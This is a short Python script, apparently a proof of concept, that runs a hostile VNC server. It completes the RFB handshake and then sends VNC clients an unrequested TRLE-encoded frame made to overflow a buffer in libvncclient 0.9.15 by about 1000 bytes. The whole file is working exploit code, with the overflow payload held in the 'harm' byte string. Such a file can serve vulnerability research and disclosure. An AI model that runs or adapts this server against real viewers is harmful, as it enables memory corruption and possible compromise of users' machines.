"""hostileserver.py: a VNC server that means harm. In turn, one connection each: a screen of 0x0, and a picture in an encoding that the
viewer never asked for (TRLE), made so that the decoder in libvncclient 0.9.15 writes about 1000 bytes past the end of its memory."""
import itertools, socket, struct, threading

turns = itertools.count()
harm = (b"\x80" + b"\1\2\3\0" * 255 + b"\1\2\3" + b"\xff" * 1500 + b"\0") * 16


def serve(s, turn):
    w, h = ((0, 0), (64, 64))[turn % 2]
    f = s.makefile("rb")
    s.sendall(b"RFB 003.008\n")
    f.read(12)
    s.sendall(b"\1\1")
    f.read(1)
    s.sendall(b"\0\0\0\0")
    f.read(1)
    s.sendall(struct.pack(">HHBBBBHHHBBBxxxI", w, h, 32, 24, 0, 1, 255, 255, 255, 16, 8, 0, 14) + b"Hostile server")
    while kind := f.read(1):
        if kind[0] == 2:
            f.read(4 * struct.unpack(">xH", f.read(3))[0])
        elif kind[0] == 3:
            f.read(9)
            s.sendall(struct.pack(">BxHHHHHi", 0, 1, 0, 0, w, h, 15) + harm)
        else:
            f.read({0: 19, 4: 7, 5: 5}[kind[0]])


listen = socket.create_server(("10.0.2.2", 5900))
while True:
    threading.Thread(target=serve, args=(listen.accept()[0], next(turns)), daemon=True).start()
